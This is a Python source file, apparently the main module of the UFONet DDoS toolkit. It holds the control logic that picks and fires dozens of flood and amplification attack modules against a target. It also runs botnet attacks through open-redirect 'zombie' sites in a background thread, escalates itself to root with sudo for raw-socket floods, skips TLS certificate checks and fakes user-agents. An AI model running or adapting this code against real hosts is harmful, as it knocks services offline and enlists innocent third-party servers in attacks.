#!/usr/bin/env python3 
# -*- coding: utf-8 -*-"
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
import os, sys, re, traceback, random, time, threading, base64, string, math
import io, socket, ssl, json, gzip
import urllib.request, urllib.error, urllib.parse

from dataclasses import fields
from urllib.parse import urlparse
try:
    from .crypto import hmac_sha1 as _crypto_hmac_sha1, derive_keys as _crypto_derive_keys, decrypt as _crypto_decrypt
except ImportError:
    from core._ensure import ensure
    if ensure('Crypto.Cipher', 'pycryptodome') is None:
        print("\n[Error] Something wrong with -crypto- libs... Aborting!\n")
        sys.exit()
    from .crypto import hmac_sha1 as _crypto_hmac_sha1, derive_keys as _crypto_derive_keys, decrypt as _crypto_decrypt
from uuid import getnode
from random import randrange, shuffle
from .settings import Settings
from .state import RunState, field_names as _state_field_names
from .settings import count_lines as core_settings_count_lines
from . import roster as _roster
from .options import UFONetOptions
from .update import Updater
from .herd import Herd
from .engine import ZombieDialer, TokenBucket, FailureTracker, build_payload_url, zombie_name
from .zombie import Zombie
from .doll import Doll
from core.tools.inspector import Inspector
from core.tools.abductor import Abductor
from core.tools.ufoscan import UFOSCAN
from core.mods.loic import LOIC
from core.mods.loris import LORIS
from core.mods.ufosyn import UFOSYN
from core.mods.spray import SPRAY
from core.mods.smurf import SMURF
from core.mods.xmas import XMAS
from core.mods.nuke import NUKE
from core.mods.tachyon import TACHYON
from core.mods.monlist import MONLIST
from core.mods.sniper import SNIPER
from core.mods.memcached import MEMCACHED
from core.mods.chargen import CHARGEN
from core.mods.cldap import CLDAP
from core.mods.ssdp import SSDP
from core.mods.qotd import QOTD
from core.mods.tftp import TFTP
from core.mods.wsdisco import WSDISCO
from core.mods.coap import COAP
from core.mods.mssql import MSSQL
from core.mods.rapidreset import RAPIDRESET
from core.mods.middlebox import MIDDLEBOX
from core.mods.slowread import SLOWREAD
from core.mods.goldeneye import GOLDENEYE
from core.mods.finflood import FINFLOOD
from core.mods.arms import ARMS
from core.mods.plex import PLEX
from core.mods.netbios import NETBIOS
from core.mods.ripv1 import RIPV1
from core.mods.ufoack import UFOACK
from core.mods.uforst import UFORST
from core.mods.droper import DROPER
from core.mods.overlap import OVERLAP
from core.mods.pinger import PINGER
from core.mods.ufoudp import UFOUDP
from core.mods.fraggle import FRAGGLE
from core.mods.sackpanic import SACKPANIC
from core.mods.getbulk import GETBULK
from core.mods.rudy import RUDY
from core.mods.pipeline import PIPELINE

DEBUG = False # use 'True' for detailed traceback

# the mothership statistics file: 'core/json/' is gitignored, so a fresh clone
# has no stats.json at all (every update_*_stats() used to died with
# FileNotFoundError until update_flying_stats() happened to create it)
MOTHERSHIP_STATS = {
    "flying": "0", "missions": "0", "scanner": "0", "transferred": "0",
    "max_chargo": "0", "completed": "0", "loic": "0", "loris": "0",
    "ufosyn": "0", "spray": "0", "smurf": "0", "fraggle": "0", "xmas": "0",
    "ufoack": "0", "uforst": "0", "droper": "0", "overlap": "0", "pinger": "0",
    "ufoudp": "0", "nuke": "0", "tachyon": "0", "monlist": "0", "sniper": "0",
    "crashed": "0",
}

class UFONet(object):

    def __init__(self):
        self.state = RunState() # per-run mutable state: counters, purge/discard lists, loadcheck [was ~65 assignments in here]
        # exit_msg / counters / flags / loadcheck stay available as same-named
        # attributes on the god object (herd.py, zombie.py and the update_*
        # methods read them there); the properties at the bottom of this module
        # route them to self.state, so the values live in exactly one place.
        self.settings = Settings() # static config: paths + runtime defaults [was ~50 hardcoded assignments in here]
        # historical attribute names stay working: every Settings field is exposed
        # as a same-named attribute on the god object, so nothing downstream changes
        for _field in fields(Settings):
            setattr(self, _field.name, getattr(self.settings, _field.name))
        # extract mothership model [BUGFIX: the old loop left 'model' unbound when
        # the file was empty (NameError); it also kept only the last line]
        try:
            with open(self.mothership_model_file, 'r') as f:
                _model_lines = f.readlines()
            self.mothership_model = _model_lines[-1].rstrip('\n') if _model_lines else ''
        except OSError: # a missing model file is not fatal: the banner prints an empty model
            self.mothership_model = ''
        self.mothership_baptism() # generating static name/id for your mothership ;-)
        self.herd = Herd(self)
        self.sem = False
        self.ctx = ssl.create_default_context() # creating context to bypass SSL cert validation (black magic)
        self.ctx.check_hostname = False
        self.ctx.verify_mode = ssl.CERT_NONE
        self.globalnet_msg_sep = "#$#" # globalnet stream separator

    def mothership_baptism(self):
        if os.path.exists(self.mothershipname) == True:
            f = open(self.mothershipname)
            self.mothership_id = f.read()
            f.close()
            self._shipname_new = False
        else:
            self.mothership_ids = [] 
            try:
                f = open(self.motherships_file)
                motherships = f.readlines()
                f.close()
                for ship in motherships:
                    ship = ship.encode("utf-8")
                    self.mothership_ids.append(base64.urlsafe_b64encode(ship))
                try:
                    self.mothership_id = str(base64.b64decode(random.choice(self.mothership_ids).strip()), 'utf-8')
                except:
                    try:
                        self.mothership_id = str(base64.b64decode(random.choice(self.mothership_ids).strip()), 'latin-1')+"\n" # id (hack&slash!) creation ;-)
                    except:
                        self.mothership_id = self.default_mothership_name
            except:
                self.mothership_id = self.default_mothership_name
            if len(str(self.mothership_id.upper())) > 20: # motherhip naming anti-cheating! ;-)
                self.mothership_id = self.default_mothership_name 
            m = open(self.mothershipname, "w") # write mothership name to a static file
            m.write(str(self.mothership_id.upper()))
            m.close()
            self._shipname_new = True

    def create_options(self, args=None):
        self.optionParser = UFONetOptions()
        self.options = self.optionParser.get_options(args)
        if not self.options:
            return False
        return self.options

    def banner_welcome(self):
        L, R = 36, 36
        def cell(left, right):
            return "||" + (left or "").ljust(L) + "#" + (right or "").ljust(R) + "||"
        sep = "#|" + ("=" * (L + 1 + R)) + "|#"
        rows = [
            ("  > Botnet [DDoS]",                              "  > Close Combat [DoS]"),
            ("",                                               ""),
            ("    |-> ZOMBIES    |-> DROIDS",                  "    |-> LOIC        |-> LORIS"),
            ("    |-> ALIENS     |-> UCAVs",                   "    |-> UFOSYN      |-> XMAS"),
            ("    |-> X-RPCs     |-> DBSTRESS",                "    |-> NUKE        |-> UFOACK"),
            ("    |-> SPRAY      |-> SMURF",                   "    |-> UFORST      |-> DROPER"),
            ("    |-> TACHYON    |-> MONLIST",                 "    |-> OVERLAP     |-> PINGER"),
            ("    |-> FRAGGLE    |-> SNIPER",                  "    |-> UFOUDP      |-> SLOWREAD"),
            ("    |-> MEMCACHED  |-> CHARGEN",                 "    |-> GOLDENEYE   |-> RAPIDRESET"),
            ("    |-> CLDAP      |-> SSDP",                    "    |-> FINFLOOD"),
            ("    |-> QOTD       |-> TFTP",                    ""),
            ("    |-> WSDISCO    |-> COAP",                    ""),
            ("    |-> MSSQL      |-> ARMS",                    ""),
            ("    |-> PLEX       |-> NETBIOS",                 ""),
            ("    |-> RIPV1      |-> MIDDLEBOX",               ""),
            ("",                                               ""),
        ]
        alien = [
            r"                     ____                       ",
            r"          ||        / /\ \      ||              ",
            r"        -(00)-     + (XX) +   -(00)-            ",
            r"   ||     ||   O ==*~~~~~~*== 0 ||        ||    ",
            r" -(00)-     O|O  (0)  XX  (0)           -(00)-  ",
            r"   ||  _____ |____\| (00) |/______|D___   ||    ",
            r"     O+!$(O)! (O)  0'----'0  (O) !(O)$!+O       ",
            r"       |OO OO|  .''.( xx ).''.  |OO OO|         ",
            r"      **+***.'.'  +X|'..'|X+  '.'***+**.        ",
            r"     .-.  .' /'--.__|_00_|__.--'\ '.  .-.       ",
            r"   +(O).)-|0|  \   x| ## |x   /  |0|-(.(O)+     ",
            r"     `-'  '-'-._'-./ -00- \.-'_.-'-'  `-'       ",
            r"        _ | ||  '-.___||___.-'  || | _          ",
            r"     .' _ | ||==O |   __   | O==|| | _ '.       ",
            r"    / .' ''.|  || | /_00_\ | ||  |.'' '. \      ",
            r" _  | '###  |  =| | ###### | |=  |' ###  |  _   ",
            r"(0)-| |(0)| '.  0\||__**_ ||/0  .' |(0)| |-(0)  ",
            r" ★  \ '._.'   '.  | \_##_/ |  .'   '._.' /  ★   ",
            r"     '.__ ____0_'.|__'--'__|.'_0____ __.'       ",
            r"    .'_.-|            YY            |-._'.      ",
        ]
        print(alien[0])
        print(alien[1] + sep)
        print(alien[2] + cell("", ""))
        for i, (lr, rr) in enumerate(rows):
            ai = i + 3
            left_art = alien[ai] if ai < len(alien) else " " * 48
            print(left_art + cell(lr, rr))
        ai = len(rows) + 3
        left_art = alien[ai] if ai < len(alien) else " " * 48
        print(left_art + sep)
        ai += 1
        left_art = alien[ai] if ai < len(alien) else " " * 48
        empty_line = "||" + (" " * (L + 1 + R)) + "||"
        print(left_art + empty_line)
        ai += 1
        left_art = alien[ai] if ai < len(alien) else " " * 48
        url = "  -> [ UFONet: https://ufonet.03c8.net ] <-"
        url_line = "||" + url.center(L + 1 + R) + "||"
        print(left_art + url_line)
        info = "   + Class: PSYoPs / " + str(self.mothership_model) + " +"
        info = info.ljust(48)
        print(info + empty_line)
        print((" " * 48) + sep)
        print("")

    def banner(self):
        print('='*75, "\n")
        print("888     888 8888888888 .d88888b.  888b    888          888    ")   
        print("888     888 888        d88P Y888b 8888b   888          888    ")
        print("888     888 888       888     888 88888b  888          888    ")
        print("888     888 8888888   888     888 888Y88b 888  .d88b.  888888 ")
        print("888     888 888       888     888 888 Y88b888 d8P  Y8b 888    ")
        print("888     888 888       888     888 888  Y88888 88888888 888    ")
        print("Y88b. .d88P 888       Y88b. .d88P 888   Y8888 Y8b.     Y88b.  ")
        print(" 'Y88888P'  888        'Y88888P'  888    Y888  'Y8888   'Y8888")       
        print(self.optionParser.description, "\n")
        print(self.optionParser.motto, "\n")
        print('='*75)

    def generate_exit_msg(self):
        self.exit_msg = "Generating random exit... \n\n"
        try:
            f = open(self.misc_file)
            m = f.readlines()
            f.close()
            self.exit_msg += " -> "+str(random.choice(m).strip())
        except:
            self.exit_msg += " -> Donate BTC (Bitcoin) to keep #UFONet (https://ufonet.03c8.net) strong!" 

    def _enroll_gui_user(self, options):
        """Interactive web-GUI user enrollment: password (+ optional TOTP)."""
        from getpass import getpass
        from .webguiauth import GuiAuth, new_totp_secret, PBKDF2_ITERATIONS
        users_file = (getattr(options, 'guiusers', '') or os.environ.get('UFONET_GUI_USERS') or 'core/json/gui_users.json')
        name = options.guiadduser
        print("\n[AI] Enrolling web GUI user: " + str(name))
        print("[AI] Users file: " + users_file + " (created 0600, PBKDF2-HMAC-SHA256 x %d)\n" % PBKDF2_ITERATIONS)
        try:
            password = getpass("-> New password: ")
            again = getpass("-> Repeat password: ")
        except (EOFError, KeyboardInterrupt):
            print("\n[Info] [AI] Enrollment aborted.\n")
            return
        if not password or password != again:
            print("\n[Error] [AI] Empty or mismatched password -> [Aborting!]\n")
            return
        totp_reply = input("\n-> Enable TOTP two-factor? (y/N)\n").strip().lower()
        secret = ""
        if totp_reply == "y" or totp_reply == "yes":
            secret = new_totp_secret()
            print("\n[AI] TOTP secret (add it to your authenticator app NOW, it is shown once):")
            print("    " + secret + "\n")
        store = GuiAuth(users_file=users_file).users
        if not store.add_user(name, password, totp_secret=secret):
            print("\n[Error] [AI] Could not enroll (user limit reached or unwritable file) -> [Aborting!]\n")
            return
        print("[Info] [AI] User enrolled. Start the GUI with: ./ufonet --gui --gui-users " + users_file + "\n")

    def AI(self):
        try:
            import turtle as AI
            print("\n[AI] Making a unique drawing using 'Turtle' (Feurzig & Papert - 1966) -> [OK!]\n")
            colors = ['red', 'purple', 'blue', 'green', 'orange', 'yellow']
            bg = random.choice(colors).strip()
            t = AI.Pen() 
            AI.bgcolor(bg)
            r = random.randrange(100,100000) 
            for x in range(r):
                t.pencolor(colors[x%6])
                w = random.randrange(100,1000) 
                t.width(x/w + 1) 
                t.forward(x)
                l = random.randrange(50,1000) 
                t.left(l) 
        except:
            print("[AI] %!$1#9#84#~... -> [Exiting!]")
            pass

    def round_float(self, num):
        return str(int(round(num, -1)))[2] # black magic

    def _report_bug_hint(self, include_results=False):
        print('-' * 60)
        print(" [AI] Something seems off. If you think this is a bug,")
        print(" please open an issue at:")
        print("   https://github.com/epsylon/ufonet/issues/new?template=bug_report.md")
        print(" Use the local template as guidance:")
        print("   docs/.github/ISSUE_TEMPLATE/bug_report.md")
        if include_results:
            print(" Attach the test logs from:")
            print("   test/results/")
        print('-' * 60 + "\n")

    def _dump_bug_report_template(self, runner_stdout):
        import platform
        version = "2.0 (R3DST4R)"
        try:
            with open(os.path.join('docs', 'VERSION'), 'r', encoding='utf-8') as f:
                last = [l.strip() for l in f.readlines() if l.strip() and not l.strip().startswith(('Date', '-'))]
                if last:
                    version = last[-1]
        except Exception:
            pass
        failed = []
        for line in (runner_stdout or '').splitlines():
            m = re.match(r'\[FAIL\]\s+(\S+).*?->\s+(\S+)', line)
            if m:
                failed.append((m.group(1), m.group(2)))
        logs = []
        for name, path in failed:
            try:
                with open(path, 'r', encoding='utf-8', errors='replace') as f:
                    body = f.read()
            except Exception as e:
                body = "(could not read log: " + str(e) + ")"
            if len(body) > 4000:
                body = body[:2000] + "\n\n...[truncated]...\n\n" + body[-2000:]
            logs.append((name, path, body))
        cmd = ' '.join(sys.argv) or './ufonet --check-ufonet'
        print("=" * 70)
        print(" [AI] Pre-filled bug_report.md (copy & paste into the GitHub issue body)")
        print("=" * 70)
        print()
        print("**Describe the bug**")
        print("`--test-ufonet` reported test failures.")
        print()
        print("**To Reproduce**")
        print("1. Run `" + cmd + "`")
        print("2. See failing test(s): " + ", ".join(n for n, _ in failed) if failed else "2. See output")
        print()
        print("**Expected behavior**")
        print("All tests in `test/run.sh` should pass.")
        print()
        print("**Running environment:**")
        print(" - UFONet version: " + version)
        print(" - Installation method: git")
        print(" - Operating system: " + platform.platform())
        print(" - Python version: " + sys.version.splitlines()[0])
        print()
        print("**Target details:**")
        print(" - Attacking techniques: n/a (self-test)")
        print(" - WAF/IPS: n/a")
        print()
        print("**Error details:**")
        print(" - Failing tests: " + (", ".join(n for n, _ in failed) if failed else "(see logs)"))
        for name, path, body in logs:
            print()
            print("<details><summary>" + name + " (" + path + ")</summary>")
            print()
            print("```")
            print(body.rstrip())
            print("```")
            print()
            print("</details>")
        print()
        print("=" * 70)

    def show_mac_address(self):
        mac = getnode() # to get physical address
        hex_mac = str(":".join(re.findall('..', '%012x' % mac)))
        return hex_mac

    def _public_ip_via_dns(self):
        try:
            import dns.resolver
        except ImportError:
            from core._ensure import ensure
            if ensure('dns.resolver', 'dnspython') is None:
                return None
            import dns.resolver
        from core._dns_pool import random_opendns
        try:
            r = dns.resolver.Resolver()
            r.nameservers = random_opendns()
            r.timeout = 3
            r.lifetime = 5
            for ans in r.resolve('myip.opendns.com', 'A'):
                ip = str(ans).strip()
                if re.match(r'^\d+\.\d+\.\d+\.\d+$', ip):
                    return ip
        except Exception:
            pass
        return None

    def _public_ip_via_http(self):
        import urllib.request
        services = [self.check_ip_service1, self.check_ip_service2, self.check_ip_service3,
                    'https://checkip.amazonaws.com', 'https://ident.me', 'https://api64.ipify.org']
        random.shuffle(services)
        ip_re = re.compile(r'^\s*(\d+\.\d+\.\d+\.\d+)\s*$')
        for url in services:
            try:
                txt = urllib.request.urlopen(url, timeout=5, context=self.ctx).read().decode('utf-8', errors='replace')
                m = ip_re.match(txt)
                if m:
                    return m.group(1)
                m2 = re.search(r'\d+\.\d+\.\d+\.\d+', txt)
                if m2:
                    return m2.group(0)
            except Exception:
                continue
        return None

    def show_ips(self):
        from core._dns_pool import random_dummy_host
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect((random_dummy_host(), 80))
            private_ip = s.getsockname()[0]
            s.close()
        except Exception:
            private_ip = "Unknown"
        public_ip = self._public_ip_via_dns() or self._public_ip_via_http() or "Unknown"
        return private_ip, public_ip

    def try_running(self, func, error, args=None):
        options = self.options
        args = args or []
        try:
            return func(*args)
        except Exception as e:
            if DEBUG == True:
                print(error, "error")
                traceback.print_exc()

    def checkeuid(self):
        try:
            euid = os.geteuid()
        except:
            print("[Error] [AI] [UFONet] doesn't work correctly in systems with closed licenses...-> [Exiting!]\n")
            print("[AI] "+self.exit_msg+"\n")
            sys.exit(2) # return
        return euid

    def start_ship_engine(self):
        self.agents = [] # generating available user-agents
        f = open(self.agents_file)
        agents = f.readlines()
        f.close()
        for agent in agents:
            self.agents.append(agent)
        self.user_agent = random.choice(self.agents).strip()
        self.search_engines = [] # available dorking search engines
        self.search_engines.append('bing')
        self.search_engines.append('duck')
        self.search_engines.append('brave')
        self.search_engines.append('mojeek')
        self.search_engines.append('yahoo')
        self.search_engines.append('startpage')
        self.search_engines.append('ecosia')
        if not os.path.exists("core/json/"): # create gui json cfg files folder
            os.mkdir("core/json/")
        self.banner_welcome()
        if getattr(getattr(self, 'options', None), 'web', False):
            if getattr(self, '_shipname_new', False):
                print("[Info] [AI] Generating ship name: " + str(self.mothership_id).strip().upper())
            else:
                print("[Info] [AI] Shipname: " + str(self.mothership_id).strip())
        self.update_flying_stats() # update flying time stats
        chargo = self.check_mothership_chargo() # check mothership chargo
        self.update_max_chargo(int(chargo)) # update max chargo stats
        self.generate_exit_msg() # generate random exit msg

    def hmac_sha1(self, key, msg):
        return _crypto_hmac_sha1(key, msg) # [extracted to core/crypto.py]

    def derive_keys(self, key):
        return _crypto_derive_keys(key) # [extracted to core/crypto.py]

    def decrypt(self, key, text):
        # thin wrapper over core.crypto.decrypt: identical scheme, identical
        # quirks (see the behaviour table in core/crypto.py). The plaintext is
        # still exposed on self.decryptedtext for the GlobalNet decrypt path.
        _out = _crypto_decrypt(key, text)
        if isinstance(_out, str):
            if _out == '':
                return '' # malformed-length payload, nothing buffered (as before)
            self.decryptedtext = _out
        elif isinstance(_out, bytes):
            self.decryptedtext = _out # non-utf8 plaintext, as before
        return None

    def _weapon_thread(self, label, target_fn):
        """A3: run one weapon and report when it finished.

        The dispatch tables used to join every thread with one flat 30-second
        deadline, so a slow weapon silently truncated a fast one and nothing
        told the operator which weapon had actually completed. Each weapon now
        announces its own completion as it happens.
        """
        def _runner():
            try:
                target_fn()
            finally:
                print("[Info] [AI] [Weapons] " + label + " -> [DONE]")
                sys.stdout.flush()
        return _runner

    def run(self, opts=None):
        if opts:
            self.create_options(opts)
        options = self.options

        options.download = False
        options.upload = False

        # start threads
        if not self.options.threads:
            self.options.threads=5 # default number of threads
        self.sem = threading.Semaphore(self.options.threads)

        # start ship engine
        self.start_ship_engine()

        # decentralized sharing pass (opt-in p2p flags): runs BEFORE the attack
        # dispatch so rosters merged from the swarm feed this very run. The old
        # placement (end of run()) was unreachable with -a/-m, which os._exit(0).
        _p2p_requested = bool(getattr(options, 'magnets', None) or getattr(options, 'p2p_sync', False) or getattr(options, 'share_torrent', False) or getattr(options, 'discover_peers', False) or getattr(options, 'deploy_agent', None))
        if _p2p_requested:
            try:
                self._run_p2p_pass(options)
            except Exception:
                if DEBUG == True:
                    traceback.print_exc()
                print("[Error] [AI] Something wrong on the decentralized sharing pass -> [Exiting!]\n")
                return

        # check proxy options
        proxy = options.proxy
        if options.proxy:
            try:
                pattern = r'http[s]?://(([0-9]|[1-9][0-9]|1[0-9]{2}|2[0-4][0-9]|25[0-5])\.){3}([0-9]|[1-9][0-9]|1[0-9]{2}|2[0-4][0-9]|25[0-5]):[0-9][0-9][0-9][0-9]'
                m = re.search(pattern, proxy)
                if m is None:
                    self.banner()
                    print ("\n[Error] [AI] Proxy malformed! (ex: 'http(s)://127.0.0.1:8118') -> [Exiting!]\n")
                    return
                else:
                    self.proxy_transport(options.proxy) # create proxy transport (also here, to be sure)
            except Exception:
                self.banner()
                print ("\n[Error] [AI] Proxy malformed! (ex: 'http(s)://127.0.0.1:8118') -> [Exiting!]\n")
                return

        # check tor connection
        if options.checktor:
            url = self.check_tor_url # TOR status checking site
            self.banner()
            print("\nSending request to: " + url + "\n")
            self.user_agent = random.choice(self.agents).strip() # shuffle user-agent
            headers = {'User-Agent' : self.user_agent, 'Referer' : self.referer} # set fake user-agent and referer
            try:
                if options.proxy: # set proxy
                    self.proxy_transport(options.proxy)
                req = urllib.request.Request(url, None, headers)
                tor_reply = urllib.request.urlopen(req, context=self.ctx).read().decode('utf-8')
                your_ip = tor_reply.split('<strong>')[1].split('</strong>')[0].strip() # extract public IP
                if not tor_reply or 'Congratulations' not in tor_reply:
                    print("It seems that Tor is not properly set.\n")
                    print(("IP address appears to be: " + your_ip + "\n"))
                else:
                    print("Congratulations!. Tor is properly being used :-)\n")
                    print(("IP address appears to be: " + your_ip + "\n"))
            except:
                print("Cannot reach TOR checker system!. Are you correctly connected?\n")
                sys.exit(2) # return

        # list available search engines
        if options.list_engines:
            self.banner()
            print("\n[Info] [AI] Available search engines for dorking ('--se <name>'):")
            print('='*48)
            for e in self.search_engines:
                print("  + " + e)
            print('='*48)
            print("\n[Info] [AI] Total: " + str(len(self.search_engines)) + " engines\n")
            print("[Info] [AI] Use 'all' or '--sa' to search across every engine. Use '--sax NAME' to exclude one.\n")
            return

        # run the UFONet test suite
        if options.testufonet:
            import subprocess
            self.banner()
            runner = os.path.join('test', 'run.sh')
            if not os.path.exists(runner):
                print("[Error] [AI] Test runner not found at: " + runner + " -> [Aborting!]\n")
                self._report_bug_hint()
                sys.exit(2)
            print("[Info] [AI] Launching UFONet test suite...")
            try:
                _date = subprocess.run(['date'], capture_output=True, text=True).stdout.strip()
            except Exception:
                _date = ''
            if _date:
                print("[Info] [AI] date: " + _date + "\n")
            else:
                print("")
            try:
                proc = subprocess.Popen(['bash', runner], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1)
            except FileNotFoundError:
                print("[Error] [AI] bash not available on this system -> [Aborting!]\n")
                self._report_bug_hint()
                sys.exit(2)
            _out_buf = []
            for _line in proc.stdout:
                sys.stdout.write(_line)
                sys.stdout.flush()
                _out_buf.append(_line)
            proc.wait()
            _full_out = ''.join(_out_buf)
            rc = proc.returncode
            print("\n[Info] [AI] Test suite finished with exit code: " + str(rc))
            if rc != 0:
                self._report_bug_hint(include_results=True)
                self._dump_bug_report_template(_full_out)
            else:
                print("[Info] [AI] All tests passed -> [OK!] :-)\n")
            sys.exit(rc)

        # run AES256+HMAC-SHA1 enc/dec tool
        if options.cryptomsg:
            from core.tools.crypter import Cipher
            print("  " + '='*44)
            print(r"                                            ")
            print(r"          ____...------------...____        ")
            print(r"     _.-'' /o/__ ____ __ __  __ \o\_`'-._   ")
            print(r"   .'     / /                    \ \     '. ")
            print(r"   |=====/o/======================\o\=====| ")
            print(r"   |____/_/________..____..________\_\____| ")
            print(r"   /   _/ \_     <_o#\__/#o_>     _/ \_   \ ")
            print(r"   \__/_____\####/0213411543/####/_____\__/ ")
            print(r"    |===\!/========================\!/===|  ")
            print(r"    |   |=|          .---.         |=|   |  ")
            print(r"    |===|o|=========/     \========|o|===|  ")
            print(r"    |   | |         \() ()/        | |   |  ")
            print(r"    |===|o|======{'-.) A (.-'}=====|o|===|  ")
            print(r"    | __/ \__    '-.\\uuu/.-'    __/ \__ |  ")
            print(r"    |==== .'.'^'.'.====|====.'.'^'.'.====|  ")
            print(r"    |  _\o/   __  {.' __  '.} _   _\o/  _|  ")
            print(r"    ''''''''''''''''''''''''''''''''''''''  ")
            print(r"     + UFONet Crypter (AES256+HMAC-SHA1)")
            print(r"  (140 plain text chars = 69 encrypted chars)")
            print("  " + '='*44 + "\n")
            text = str(input("-> Enter TEXT: "))
            input_key = str(input("\n-> Enter KEY: "))
            key = base64.b64encode(input_key.encode('utf-8')).decode('utf-8')
            c = Cipher(key, text)
            msg = c.encrypt()
            msg = msg.decode('utf-8')
            c.set_text(msg)
            print("\n" + "  " + '-'*44)
            print('\n-> Ciphertext: [', msg, ']')
            print('\n-> Length:', len(msg))
            print("\n" + "  " + '-'*44)
            print('\n-> Key (share it using SNEAKNET!):', input_key)
            print('\n-> Decryption PoC:', c.decrypt().decode('utf-8'), "\n")
 
        # enroll a web GUI user (password + optional TOTP) and exit
        if getattr(options, 'guiadduser', None):
            self._enroll_gui_user(options)
            return

        # run shownet tool
        if options.shownet:
            hex_mac = self.show_mac_address()
            self.banner()
            print("-> Network Info:")
            print('='*44)
            print("-"*35)
            print("|- MAC Address :", hex_mac)
            print("|" +"-"*34)
            private_ip, public_ip = self.show_ips()
            print("|- IP Private  :", private_ip)
            print("|" +"-"*34)
            self.check_ip_services = [self.check_ip_service1, self.check_ip_service2] # shuffle check ip services
            self.check_ip_service = random.choice(self.check_ip_services).strip() # shuffle user-agent
            t = urlparse(self.check_ip_service)
            name_service = t.netloc
            print("|- IP Public   :", public_ip +" | ["+name_service+"]")
            print("-"*35)
            print('='*75, "\n")
            return

        # run UFOSCAN tool (check EUID when running UFOSCAN)
        if options.xray:
            euid = self.checkeuid()
            if euid != 0:
                print("[Info] [AI] [Control] [UFOSCAN] (--xray) not started as root...\n")
                try:
                    args = ['sudo', sys.executable] + sys.argv
                    os.execvpe('sudo', args, os.environ)
                except:
                    pass # keep running
            else:
                if not options.xrayps:
                    options.xrayps = str("1-1024") # default scanning ports (1-1024)
                ports = options.xrayps
                try:
                    portX, portY = ports.split('-')
                    try:
                        portX = int(portX)
                        portY = int(portY)
                    except:
                        portX = 1
                        portY = 1024
                        print("[Error] [AI] [UFOSCAN] Something wrong with range of ports selected. Using by default: 1-1024...\n")
                except:
                    portX = 1
                    portY = 1024
                    print("[Info] [AI] [UFOSCAN] Not any range of ports selected. Using by default: 1-1024...\n")
                self.banner()
                print("\n[AI] Analizing target to extract interesting information... Be patient!\n")
                print('='*22 + '\n')
                try:
                    self.instance = UFOSCAN() # instance main class for scanning operations
                    xray = self.instance.scanning(options.xray, portX, portY)
                except Exception as e:
                    print ("[Error] [AI] Something wrong scanning... Not any data stream found! -> [Exiting!]\n")
                    if DEBUG == True:
                        traceback.print_exc()
                    return

        # show code timeline
        if options.timeline:
            f = open(self.timeline_file, 'r')
            releases = f.readlines()
            f.close()
            self.banner()
            print("-> Code timeline:")
            print('='*44)
            print("-"*35)
            for r in releases:
                print(r.strip('\n'))
            print("-"*35)
            print('='*75, "\n")
            return

        # print some examples
        if options.examples:
            f = open(self.examples_file, 'r')
            examples = f.readlines()
            f.close()
            self.banner()
            for e in examples:
                print(e.strip('\n'))
            return

        # check EUID for the raw-socket weapons (root required for open 'raw
        # sockets'); the GUI invokes 'sudo' directly. [was: one near-identical
        # block per weapon -- deduplicated into this table]
        _root_weapons = [
            ('ufosyn', 'UFOSYN'), ('spray', 'SPRAY'), ('smurf', 'SMURF'),
            ('fraggle', 'FRAGGLE'), ('xmas', 'XMAS'), ('ufoack', 'UFOACK'),
            ('uforst', 'UFORST'), ('droper', 'DROPER'), ('overlap', 'OVERLAP'),
            ('pinger', 'PINGER'), ('ufoudp', 'UFOUDP'), ('nuke', 'NUKE'),
            ('tachyon', 'TACHYON'), ('monlist', 'MONLIST'), ('sniper', 'SNIPER'),
        ]
        for _flag, _label in _root_weapons:
            if getattr(options, _flag, None):
                euid = self.checkeuid()
                if euid != 0:
                    print("[Info] [AI] [Control] [" + _label + "] (--" + _flag + ") not started as root...\n")
                    try:
                        args = ['sudo', sys.executable] + sys.argv
                        os.execvpe('sudo', args, os.environ)
                    except Exception: # was: bare except; keep running, but the weapon will fail
                        pass


        # mod-only target: -m takes precedence over -a, and forces exit after firing (no zombie flow)
        _mod_target = getattr(options, 'mod_target', None)
        _attack_target = _mod_target or options.target
        _mods_fired = []
        _mods_skipped = []
        _banner_shown = False
        _zombie_thread = None
        _zombie_thread_started = False
        if options.target and not _mod_target and any([
            options.loic, options.loris, options.ufosyn, options.spray, options.smurf,
            options.fraggle, options.xmas, options.ufoack, options.uforst, options.droper,
            options.overlap, options.pinger, options.ufoudp, options.nuke, options.tachyon,
            options.monlist, options.sniper, options.dbstress,
            options.memcached, options.chargen, options.cldap, options.ssdp, options.qotd,
            options.tftp, options.wsdisco, options.coap, options.mssql, options.middlebox,
            options.finflood, options.arms, options.plex, options.netbios, options.ripv1,
            options.rapidreset, options.slowread, options.goldeneye,
        ]):
            try:
                from core._botnet import is_placeholder as _is_ph
                _zombies_parallel = self.extract_zombies() or []
                _zombies_parallel = [z for z in _zombies_parallel if not _is_ph(z)]
                if _zombies_parallel:
                    options.target = self.parse_url_encoding(options.target)
                    self.banner()
                    _banner_shown = True
                    def _zombie_run():
                        try:
                            self.attacking(_zombies_parallel, options.target)
                            self.update_missions_stats()
                        except Exception:
                            if DEBUG:
                                traceback.print_exc()
                    _zombie_thread = threading.Thread(target=_zombie_run)
                    _zombie_thread.daemon = True
                    _zombie_thread.start()
                    _zombie_thread_started = True
                else:
                    self.banner()
                    print("\n[Error] [AI] No real zombies found in botnet/zombies.txt (all placeholders).")
                    print("[Info] [AI] Populate it via dorking: ./ufonet -s 'page.php?url=' (or --auto-search / --sd botnet/dorks.txt)")
                    print("[Info] [AI] -> Skipping open-redirect attack; Extra Attack(s) (if any) will still run directly against the target.\n")
            except Exception:
                if DEBUG:
                    traceback.print_exc()
        if _mod_target:
            _extras_present = any([
                options.loic, options.loris, options.ufosyn, options.spray, options.smurf,
                options.fraggle, options.xmas, options.ufoack, options.uforst, options.droper,
                options.overlap, options.pinger, options.ufoudp, options.nuke, options.tachyon,
                options.monlist, options.sniper, options.dbstress,
                options.memcached, options.chargen, options.cldap, options.ssdp, options.qotd,
                options.tftp, options.wsdisco, options.coap, options.mssql, options.middlebox,
                options.finflood, options.arms, options.plex, options.netbios, options.ripv1,
                options.rapidreset, options.slowread, options.goldeneye,
            ])
            if not _extras_present:
                self.banner()
                print('='*55)
                print("[Info] [AI] Mod-only mode -> [-m " + str(_mod_target) + "]")
                print('='*55)
